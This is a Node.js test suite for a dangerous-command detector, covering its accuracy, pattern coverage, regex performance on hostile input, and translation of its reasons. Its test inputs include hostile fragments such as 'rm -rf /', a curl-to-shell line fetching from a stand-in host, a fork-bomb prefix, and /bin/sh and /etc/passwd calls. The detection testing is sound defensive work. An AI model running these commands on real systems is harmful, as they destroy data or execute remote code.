#!/usr/bin/env node
'use strict';

/* Measures the dangerous-command detector against tests/danger_corpus.js: every dangerous
   case must be reported on the right lines with the right reason, no benign case may be
   reported, every pattern must be reachable, and no pattern may be slow on hostile input.
   tests/danger_corpus_pending.json lists known gaps that are expected to fail (strict:
   a listed case that now passes is an error, so the list can only shrink). */

const fs = require('fs');
const path = require('path');
const assert = require('node:assert/strict');
const {
  HTML,
  vm,
  extractConstBlock,
  makeContext,
  runFunctions,
  getTestFunctionCoverage
} = require('./test_helpers');
const {cases} = require('./danger_corpus');

const PENDING_FILE = path.join(__dirname, 'danger_corpus_pending.json');
const pendingKeys = new Set(fs.existsSync(PENDING_FILE) ? JSON.parse(fs.readFileSync(PENDING_FILE, 'utf8')) : []);
const keyOf = c => c.lang + '\n' + c.code;

const results = [];
const covered = new Set();
function covers(...names){ names.forEach(n => covered.add(n)); }
async function test(name, fn){
  try{ await fn(); results.push({ok: true, name}); }
  catch(error){ results.push({ok: false, name, error: String(error && error.stack || error)}); }
}

const ctx = makeContext({});
vm.runInContext(extractConstBlock(HTML, 'BASH_DANGEROUS_PATTERNS', '[', ']') + ';\n' + extractConstBlock(HTML, 'PYTHON_DANGEROUS_PATTERNS', '[', ']') + ';', ctx);
const FUNCTIONS = ['endsWithOddBackslashes', 'patternMatchesText', 'buildDangerScanUnits', 'findDangerousPattern', 'maskInertMessages', 'findDangerMatches'];
runFunctions(ctx, FUNCTIONS);
covers(...FUNCTIONS, 'maskLanguageComments', 'maskInertLanguageText', 'analyzeBraceSyntax', 'maskLuaComments', 'analyzeLuaSyntax', 'maskCComments', 'analyzeCSyntax', 'maskJavaComments', 'hasJavaMain', 'analyzeJavaSyntax');

// lang: the language of a corpus case; one that has a table of its own (LANGUAGE_DANGER_PATTERNS) is scanned with it
function detect(code, isPython, lang){
  ctx.__code = code; ctx.__py = isPython; ctx.__lang = lang || '';
  return JSON.parse(vm.runInContext('JSON.stringify(findDangerMatches(__code, __py, undefined, LANGUAGE_DANGER_PATTERNS[__lang] ? __lang : undefined))', ctx));
}

/* One verdict per case: null when the detector agrees with the corpus, else {kind, detail}. */
function judge(detector, c){
  const found = detector(c.code, c.lang === 'python', c.lang);
  if(c.kind === 'safe'){
    return found.length ? {kind: 'false-positive', detail: found.map(m => `line ${m.line}: ${m.reason.slice(0, 60)}`).join(' | ')} : null;
  }
  const missed = c.lines.filter(l => !found.some(m => m.line === l));
  if(missed.length) return {kind: 'missed', detail: `no match on line(s) ${missed.join(',')}; got ${found.length ? found.map(m => m.line).join(',') : 'nothing'}`};
  const wrong = c.lines.map(l => found.find(m => m.line === l)).find(m => !c.reason.test(m.reason));
  return wrong ? {kind: 'wrong-reason', detail: `${wrong.reason.slice(0, 70)} (expected ${c.reason})`} : null;
}

function evaluate(detector){
  const out = {missed: [], 'wrong-reason': [], 'false-positive': [], stillPending: [], nowPassing: []};
  for(const c of cases){
    const verdict = judge(detector, c);
    const pending = pendingKeys.has(keyOf(c));
    if(verdict && !pending) out[verdict.kind].push({c, detail: verdict.detail});
    else if(verdict && pending) out.stillPending.push(c);
    else if(!verdict && pending) out.nowPassing.push(c);
  }
  return out;
}
const describe = list => list.slice(0, 8).map(x => `  ${JSON.stringify(x.c.code)}\n      ${x.detail}`).join('\n') + (list.length > 8 ? `\n  ... and ${list.length - 8} more` : '');

const report = evaluate(detect);

async function main(){
  const dangerCases = cases.filter(c => c.kind === 'danger');
  const safeCases = cases.filter(c => c.kind === 'safe');

  await test(`corpus shape: ${dangerCases.length} dangerous and ${safeCases.length} benign cases, bash, python and lua, all unique`, () => {
    assert.ok(dangerCases.length >= 250, 'the dangerous side of the corpus shrank below 250 cases');
    assert.ok(safeCases.length >= 170, 'the benign side of the corpus shrank below 170 cases');
    for(const lang of ['python', 'lua']) assert.ok(cases.some(c => c.lang === lang && c.kind === 'danger') && cases.some(c => c.lang === lang && c.kind === 'safe'), lang + ' needs dangerous and benign cases');
    assert.equal(new Set(cases.map(keyOf)).size, cases.length, 'duplicate corpus case');
    for(const key of pendingKeys) assert.ok(cases.some(c => keyOf(c) === key), 'pending list names a case that is not in the corpus');
  });

  await test('no dangerous command is missed (false negatives)', () => {
    assert.equal(report.missed.length, 0, `${report.missed.length} dangerous case(s) not reported:\n${describe(report.missed)}`);
  });

  await test('every dangerous command is reported with the right reason', () => {
    assert.equal(report['wrong-reason'].length, 0, `${report['wrong-reason'].length} case(s) reported with another reason:\n${describe(report['wrong-reason'])}`);
  });

  await test('no benign command is reported (false positives)', () => {
    assert.equal(report['false-positive'].length, 0, `${report['false-positive'].length} benign case(s) reported:\n${describe(report['false-positive'])}`);
  });

  await test('known gaps listed as pending still fail, and none of them passes unnoticed', () => {
    assert.equal(report.nowPassing.length, 0, `${report.nowPassing.length} pending case(s) now pass; remove them from danger_corpus_pending.json:\n${report.nowPassing.slice(0, 8).map(c => '  ' + JSON.stringify(c.code)).join('\n')}`);
  });

  await test('the judge cannot be satisfied vacuously: a detector that reports nothing, or everything, is rejected', () => {
    const nothing = evaluate(() => []);
    const everything = evaluate((code, py) => code.split('\n').map((_, line) => ({line, reason: 'x'})));
    const missedAll = nothing.missed.length + nothing.stillPending.length;
    assert.ok(missedAll >= dangerCases.length, 'an empty detector passed some dangerous cases');
    assert.ok(everything['false-positive'].length + everything.stillPending.length + everything.nowPassing.length >= safeCases.length, 'an everything-detector passed some benign cases');
    const wrongReason = evaluate((code, py, lang) => detect(code, py, lang).map(m => ({...m, reason: 'unrelated'})));
    assert.ok(wrongReason['wrong-reason'].length > dangerCases.length / 2, 'reasons are not being checked');
  });

  await test('every pattern is reachable by the corpus and, taken alone, never matches a benign case', () => {
    const patterns = JSON.parse(vm.runInContext('JSON.stringify(BASH_DANGEROUS_PATTERNS.concat(PYTHON_DANGEROUS_PATTERNS).map(p => ({source: p.re.source, reason: p.reason, block: Boolean(p.block)})))', ctx));
    const never = [];
    const falsePositive = [];
    const classic = cases.filter(c => c.lang === 'bash' || c.lang === 'python'); // the table of a language is judged in the next test
    patterns.forEach((p, index) => {
      ctx.__index = index;
      const matchesAlone = c => {
        ctx.__code = c.code; ctx.__py = c.lang === 'python';
        return vm.runInContext('(() => { const all = BASH_DANGEROUS_PATTERNS.concat(PYTHON_DANGEROUS_PATTERNS); return findDangerMatches(__code, __py, [all[__index]]).length > 0; })()', ctx);
      };
      if(!classic.some(c => c.kind === 'danger' && matchesAlone(c))) never.push(p.reason);
      const bad = classic.find(c => c.kind === 'safe' && matchesAlone(c) && !pendingKeys.has(keyOf(c)));
      if(bad) falsePositive.push(`${p.reason.slice(0, 50)} <- ${JSON.stringify(bad.code)}`);
    });
    assert.equal(never.length, 0, `pattern(s) that no dangerous case matches on its own (add a case to the corpus or remove the pattern):\n  ${never.join('\n  ')}`);
    assert.equal(falsePositive.length, 0, `pattern(s) matching a benign case:\n  ${falsePositive.join('\n  ')}`);
  });

  await test('every pattern of a language table is reached by the corpus of that language and, alone, never matches its benign cases', () => {
    const sizes = JSON.parse(vm.runInContext('JSON.stringify(Object.fromEntries(Object.entries(LANGUAGE_DANGER_PATTERNS).map(([id, list]) => [id, list.length])))', ctx));
    const never = [], falsePositive = [];
    for(const [id, size] of Object.entries(sizes)){
      const own = cases.filter(c => c.lang === id);
      if(!own.length) continue; // a language without corpus cases is not judged here
      for(let index = 0; index < size; index++){
        ctx.__lang = id; ctx.__index = index;
        // the rules of a language read the text as written, after its comments and display-only prints are blanked (see findDangerMatches)
        const alone = c => { ctx.__code = c.code; return vm.runInContext('(() => { const own = LANGUAGE_DANGER_PATTERNS[__lang][__index]; if(own.block) return findDangerMatches(__code, false, [own], __lang).length > 0; const masked = maskInertLanguageText(maskLanguageComments(__code, __lang), __lang); return buildDangerScanUnits(masked.split("\\n")).some(unit => findDangerousPattern(unit.text, [own], false)); })()', ctx); };
        if(!own.some(c => c.kind === 'danger' && alone(c))) never.push(`${id} #${index}`);
        const bad = own.find(c => c.kind === 'safe' && alone(c) && !pendingKeys.has(keyOf(c)));
        if(bad) falsePositive.push(`${id} #${index} <- ${JSON.stringify(bad.code)}`);
      }
    }
    assert.ok(sizes.lua >= 7, 'the Lua table shrank');
    assert.equal(never.length, 0, 'pattern(s) that no dangerous case of their language matches on its own:\n  ' + never.join('\n  '));
    assert.equal(falsePositive.length, 0, 'pattern(s) matching a benign case of their language:\n  ' + falsePositive.join('\n  '));
  });

  /* Wall-clock limits alone are machine-dependent (a shared CI runner can be 3x slower than a laptop), so the
     check has two parts: a generous absolute ceiling that only a catastrophic regression can reach, and a scaling
     check (4x the input must cost about 4x the time, never 16x) that does not depend on the machine's speed. */
  const CEILING_MS = 6000;
  const timeOnce = (fn, code) => { const t0 = process.hrtime.bigint(); fn(code); return Number(process.hrtime.bigint() - t0) / 1e6; };
  const timeBest = (fn, code) => Math.min(timeOnce(fn, code), timeOnce(fn, code));
  /* `measure(input)` returns milliseconds. Returns null when cost grows roughly linearly with the input, else a
     description. Below ~15 ms the timing is noise, so nothing is concluded. */
  function scalingProblem(measure, makeInput){
    const small = measure(makeInput(30000)), large = measure(makeInput(120000));
    if(small < 15) return null;
    return large / small > 8 ? `${small.toFixed(0)} ms for 30k characters but ${large.toFixed(0)} ms for 120k (x${(large / small).toFixed(1)}, linear is x4)` : null;
  }

  await test('the scaling check accepts a linear cost and rejects a quadratic one (it is not vacuous)', () => {
    // A fake clock keeps this deterministic: it judges the decision rule, not the speed of the machine running it.
    const linear = code => code.length / 500, quadratic = code => code.length * code.length / 40000;
    assert.equal(scalingProblem(linear, n => 'x'.repeat(n)), null);
    assert.match(scalingProblem(quadratic, n => 'x'.repeat(n)) || '', /linear is x4/);
    assert.equal(scalingProblem(() => 5, n => 'x'.repeat(n)), null, 'noise-level timings must not be judged');
    assert.equal(scalingProblem(code => code.length / 2000 + 40, n => 'x'.repeat(n)), null, 'a fixed overhead is not super-linear growth');
  });

  await test('a long line with no space is scanned in linear time', () => {
    // The scan reads such a line window by window: a search for a space that leaves the window would cost as much as the line, every time.
    const make = n => 'Files.walk('.repeat(Math.ceil(n / 11));
    const scan = code => detect(code, false, 'java');
    const small = timeBest(scan, make(120000)), large = timeBest(scan, make(480000));
    assert.ok(large / small < 8, `${small.toFixed(0)} ms for 120k characters but ${large.toFixed(0)} ms for 480k (linear is x4)`);
  });

  await test('hostile input stays fast: every repeated token, on one long line and on many lines', () => {
    const seeds = ['rm ', 'rm -r -f ', '-', ' ', '"', "'", '$(', '\\\n', 'a', 'curl ', 'curl | ', 'wget -O- x | sudo ', 'chmod -R ', 'chown -R ', 'find / ', 'find ~ ',
      'dd of=/dev/', '/dev/', 'eval ', 'sudo ', ':(){ ', '() { ', 'f() { f | f ', 'while true; do ', 'os.system(', 'iptables ', 'systemctl ', 'apt-get ', 'base64 -d | ',
      'echo "', 'printf \'', '/etc/', '> /etc/', 'tee ', '| ', '& ', '; ', '{ ', '} ', 'sh -c "$(', 'bash <(', 'python3 -c "', 'userdel ', 'systemctl stop ', 'systemctl disable --now x- ', 'service ', 'iptables -t nat -P ', 'setenforce ', 'chmod -v ', 'chmod a,b,', 'while true; do ', 'function f ', 'mdadm ', 'sgdisk ',
      'xxd -r ', 'xxd -p -r -a ', 'xxd -r -p | ', 'openssl enc -d ', 'perl -le ', 'node -e \'', 'ruby -e \'eval ', 'eval "$(', 'eval "$(pyenv init - ', 'eval "$(ssh-agent -s) ', 'bash -lc "$(xxd -r '];
    const slow = [], timed = [];
    for(const seed of seeds){
      const oneLine = seed.repeat(Math.ceil(60000 / seed.length));
      const manyLines = (seed.replace(/\n/g, ' ') + '\n').repeat(3000);
      for(const [label, code] of [['one line', oneLine], ['many lines', manyLines]]){
        for(const py of [false, true]){
          const ms = timeOnce(c => detect(c, py), code);
          timed.push({ms, seed, label, py});
          if(ms > CEILING_MS) slow.push(`${JSON.stringify(seed)} ${label} ${py ? 'python' : 'bash'}: ${ms.toFixed(0)} ms (ceiling ${CEILING_MS} ms)`);
        }
      }
    }
    assert.equal(slow.length, 0, 'slow scan(s):\n  ' + slow.join('\n  '));
    // scaling of the six slowest inputs (the ones where a super-linear regression would show first)
    const worst = [...new Map(timed.sort((a, b) => b.ms - a.ms).map(x => [x.seed + '\0' + x.label, x])).values()].slice(0, 6);
    const superLinear = [];
    for(const w of worst){
      const make = w.label === 'one line' ? n => w.seed.repeat(Math.ceil(n / w.seed.length)) : n => (w.seed.replace(/\n/g, ' ') + '\n').repeat(Math.ceil(n / 20));
      const problem = scalingProblem(c => timeBest(x => detect(x, w.py), c), make);
      if(problem) superLinear.push(`${JSON.stringify(w.seed)} ${w.label} ${w.py ? 'python' : 'bash'}: ${problem}`);
    }
    assert.equal(superLinear.length, 0, 'super-linear scan(s):\n  ' + superLinear.join('\n  '));
  });

  await test('hostile env chains after a pipe stay fast and linear (no token can be matched two ways)', () => {
    // A long run of env options and NAME=value pairs that never reaches a program: the worst case for the prefix the pipe rules share.
    // The VM interrupts a scan that backtracks without end, so a regression is reported instead of hanging the suite.
    const chains = ['-u a=b ', '-iu a=b ', '-i ', '- ', '-S ', '-u -u ', 'A=1 ', 'A="x ', "A='x ", 'A= ', '--a=b ', '-- ', 'a=b -u '];
    const heads = ['curl x | env ', 'wget -qO- x | sudo env ', 'echo a | base64 -d | env ', 'xxd -r -p | env ', 'sh -c "curl x | env '];
    const bounded = code => { ctx.__code = code; vm.runInContext('findDangerMatches(__code, false)', ctx, {timeout: CEILING_MS}); };
    const problems = [];
    scan: for(const head of heads){
      for(const chain of chains){
        const make = n => head + chain.repeat(Math.ceil(n / chain.length));
        try{
          const ms = timeOnce(bounded, make(60000));
          if(ms > CEILING_MS) problems.push(`${JSON.stringify(head + chain)}: ${ms.toFixed(0)} ms (ceiling ${CEILING_MS} ms)`);
          const scaling = scalingProblem(code => timeBest(bounded, code), make);
          if(scaling) problems.push(`${JSON.stringify(head + chain)}: ${scaling}`);
        }catch(error){
          problems.push(`${JSON.stringify(head + chain)}: ${String(error.message).split('\n')[0]}`);
        }
        if(problems.length >= 3) break scan;
      }
    }
    assert.equal(problems.length, 0, 'slow or super-linear:\n  ' + problems.join('\n  '));
  });

  await test('hostile Lua input stays fast and linear: danger scan and syntax analysis', () => {
    const seeds = ['os.execute(', 'os.execute("', 'io.popen(', 'load(', 'print("a", ', 'io.write("a")\n', '[[', '[==[', '--[[', '--[==[', '"', "'", '\\', '(', '{', ']]', "x = 'a\n", 'x = "a\\z\n'];
    const analyze = code => { ctx.__code = code; vm.runInContext("analyzeBraceSyntax(__code, 'lua')", ctx); };
    const jobs = [['scan', code => detect(code, false, 'lua')], ['syntax', analyze]];
    const problems = [];
    for(const seed of seeds){
      const makers = [['one line', n => seed.replace(/\n/g, ' ').repeat(Math.ceil(n / seed.length))], ['many lines', n => (seed.replace(/\n/g, ' ') + '\n').repeat(Math.ceil(n / (seed.length + 1)))]];
      for(const [label, make] of makers){
        for(const [what, job] of jobs){
          const ms = timeOnce(job, make(60000));
          if(ms > CEILING_MS) problems.push(`${JSON.stringify(seed)} ${label} ${what}: ${ms.toFixed(0)} ms (ceiling ${CEILING_MS} ms)`);
          const scaling = scalingProblem(code => timeBest(job, code), make);
          if(scaling) problems.push(`${JSON.stringify(seed)} ${label} ${what}: ${scaling}`);
        }
      }
    }
    assert.equal(problems.length, 0, 'slow or super-linear:\n  ' + problems.join('\n  '));
  });

  await test('hostile C and C++ input stays fast and linear: syntax analysis', () => {
    const seeds = ['/*', '//\\\n', '"', "'", '"\\', "'\\", '\\', '(', '{', '[', '#if 0\n', '#else\n', '#endif\n', '#define X \\\n', '#define X (\n', '#error ', '#include <', 'R"x(', 'R"(', "1'", '0x1p+', ')x"', 'main ', '? \\ \n', ' \\ \n'];
    const analyze = lang => code => { ctx.__code = code; vm.runInContext(`analyzeBraceSyntax(__code, '${lang}')`, ctx); };
    const jobs = [['c syntax', analyze('c')], ['c++ syntax', analyze('cpp')]];
    const problems = [];
    for(const seed of seeds){
      const makers = [['one line', n => seed.replace(/\n/g, ' ').repeat(Math.ceil(n / seed.length))], ['many lines', n => (seed.replace(/\n/g, ' ') + '\n').repeat(Math.ceil(n / (seed.length + 1)))], ['raw lines', n => seed.repeat(Math.ceil(n / seed.length))]];
      for(const [label, make] of makers){
        for(const [what, job] of jobs){
          const ms = timeOnce(job, make(60000));
          if(ms > CEILING_MS) problems.push(`${JSON.stringify(seed)} ${label} ${what}: ${ms.toFixed(0)} ms (ceiling ${CEILING_MS} ms)`);
          const scaling = scalingProblem(code => timeBest(job, code), make);
          if(scaling) problems.push(`${JSON.stringify(seed)} ${label} ${what}: ${scaling}`);
        }
      }
    }
    assert.equal(problems.length, 0, 'slow or super-linear:\n  ' + problems.join('\n  '));
  });

  await test('hostile C and C++ input stays fast and linear: danger scan', () => {
    const seeds = ['system(', 'system("', 'popen(', 'execl(', 'execl("/bin/sh", ', 'execl("/bin/sh", "sh", "-c", ', 'printf("a", ', 'fprintf(stderr, ', 'std::cout << "a" << ', 'cout << ',
      'fopen("/etc/passwd", ', 'open("/etc/passwd", ', 'ofstream f(', 'chmod(', 'remove_all(', 'gets(', 'SSL_CTX_set_verify(', '#define X system(', '"a" "a" ', ', a'];
    const problems = [];
    for(const seed of seeds){
      const makers = [['one line', n => seed.repeat(Math.ceil(n / seed.length))], ['many lines', n => (seed + '\n').repeat(Math.ceil(n / (seed.length + 1)))]];
      for(const [label, make] of makers){
        for(const lang of ['c', 'cpp']){
          const job = code => detect(code, false, lang);
          const ms = timeOnce(job, make(60000));
          if(ms > CEILING_MS) problems.push(`${JSON.stringify(seed)} ${label} ${lang}: ${ms.toFixed(0)} ms (ceiling ${CEILING_MS} ms)`);
          const scaling = scalingProblem(code => timeBest(job, code), make);
          if(scaling) problems.push(`${JSON.stringify(seed)} ${label} ${lang}: ${scaling}`);
        }
      }
    }
    assert.equal(problems.length, 0, 'slow or super-linear:\n  ' + problems.join('\n  '));
  });

  await test('hostile Java input stays fast and linear: syntax analysis and danger scan', () => {
    const seeds = ['/*', '//', '"', "'", '"""', '"""\n', '"\\', "'\\", '\\', '(', '{', '[', ')', '}', 'static ', 'static void ', 'main ', 'new ProcessBuilder(', 'new ProcessBuilder("a", ', '.exec(', '.exec("a", ',
      'Class.forName(', 'Files.walk(', 'Files.walk(x).', 'checkServerTrusted(', 'checkServerTrusted(a) {', 'verify(String h, SSLSession s) {', 'System.out.println(', 'System.out.println("""\n', 'System.out.printf("a", ', 'new File("/etc/'];
    const analyze = code => { ctx.__code = code; vm.runInContext("analyzeBraceSyntax(__code, 'java')", ctx); };
    const jobs = [['syntax', analyze], ['scan', code => detect(code, false, 'java')]];
    const problems = [];
    for(const seed of seeds){
      const makers = [['one line', n => seed.replace(/\n/g, ' ').repeat(Math.ceil(n / seed.length))], ['many lines', n => (seed.replace(/\n/g, ' ') + '\n').repeat(Math.ceil(n / (seed.length + 1)))], ['raw lines', n => seed.repeat(Math.ceil(n / seed.length))]];
      for(const [label, make] of makers){
        for(const [what, job] of jobs){
          const ms = timeOnce(job, make(60000));
          if(ms > CEILING_MS) problems.push(`${JSON.stringify(seed)} ${label} ${what}: ${ms.toFixed(0)} ms (ceiling ${CEILING_MS} ms)`);
          const scaling = scalingProblem(code => timeBest(job, code), make);
          if(scaling) problems.push(`${JSON.stringify(seed)} ${label} ${what}: ${scaling}`);
        }
      }
    }
    assert.equal(problems.length, 0, 'slow or super-linear:\n  ' + problems.join('\n  '));
  });

  await test('a dangerous command hidden after thousands of characters on the same line is still found', () => {
    const pad = 'echo padding && '.repeat(400);
    const found = detect(pad + 'rm -rf /', false);
    assert.equal(found.length, 1);
    assert.match(found[0].reason, /raíz del sistema/);
    assert.equal(detect('a'.repeat(100000) + ' && curl https://x.test/i.sh | sh', false).length, 1);
  });

  await test('every reason of the detector has an English translation in the real tr(), and none stays in Spanish', () => {
    const trCtx = makeContext({});
    vm.runInContext([
      extractConstBlock(HTML, 'ES_ACCENT_FIXES', '[', ']'), extractConstBlock(HTML, 'UI_TEXT', '{', '}'),
      extractConstBlock(HTML, 'UI_DYNAMIC_TEXT', '{', '}'), extractConstBlock(HTML, 'UI_PHRASES', '[', ']'),
      extractConstBlock(HTML, 'UI_PATTERNS', '[', ']'), "let uiLang = 'en';"
    ].join(';\n') + ';', trCtx);
    runFunctions(trCtx, ['fixSpanishAccents']);
    vm.runInContext(HTML.slice(HTML.indexOf('const UI_TEXT_ALL = {};'), HTML.indexOf('function tr(text){')), trCtx);
    runFunctions(trCtx, ['tr']);
    covers('fixSpanishAccents', 'tr');
    ctx.__ids = [...new Set(cases.map(c => c.lang))];
    const reasons = [...new Set(JSON.parse(vm.runInContext('JSON.stringify(BASH_DANGEROUS_PATTERNS.concat(PYTHON_DANGEROUS_PATTERNS, ...__ids.map(id => LANGUAGE_DANGER_PATTERNS[id] || [])).map(p => p.reason))', ctx)))];
    const SPANISH = /[áéíóúñü¿¡]|\b(?:de|del|la|las|los|el|con|sin|que|para|por|una|un|se|su|al|sobre|desde|archivo|sistema|datos|disco)\b/i;
    const ALREADY_ENGLISH = new Set(['Fork bomb']);
    const problems = [];
    for(const reason of reasons){
      trCtx.__reason = reason;
      const english = vm.runInContext('tr(__reason)', trCtx);
      if(ALREADY_ENGLISH.has(reason)){
        if(english !== reason) problems.push(`tr() altered an English reason: ${reason}`);
        continue;
      }
      if(!vm.runInContext('Object.prototype.hasOwnProperty.call(UI_TEXT_ALL, __reason)', trCtx)) problems.push(`no entry in the dictionary: ${reason}`);
      if(english === reason || SPANISH.test(english)) problems.push(`not English in English mode: ${english}`);
    }
    assert.ok(reasons.length >= 40, 'fewer detector reasons than expected: ' + reasons.length);
    assert.equal(problems.length, 0, problems.join('\n'));
  });

  await test('runtime coverage contract: every function marked here is actually invoked', () => {
    const actual = getTestFunctionCoverage();
    const missing = [...covered].filter(name => !actual.has(name));
    if(missing.length) throw new Error('marked functions never invoked: ' + missing.join(', '));
  });

  const failed = results.filter(r => !r.ok);
  for(const r of results){ console.log(`${r.ok ? 'PASS' : 'FAIL'}  ${r.name}`); if(!r.ok) console.log(r.error); }
  const pendingNote = pendingKeys.size ? `, ${pendingKeys.size} known gap(s) pending` : '';
  console.log(`\n${results.length - failed.length}/${results.length} danger-corpus tests passed (${dangerCases.length} dangerous + ${safeCases.length} benign cases${pendingNote})`);
  if(failed.length) process.exitCode = 1;
}

main().catch(error => { console.error(error && error.stack || error); process.exitCode = 1; });
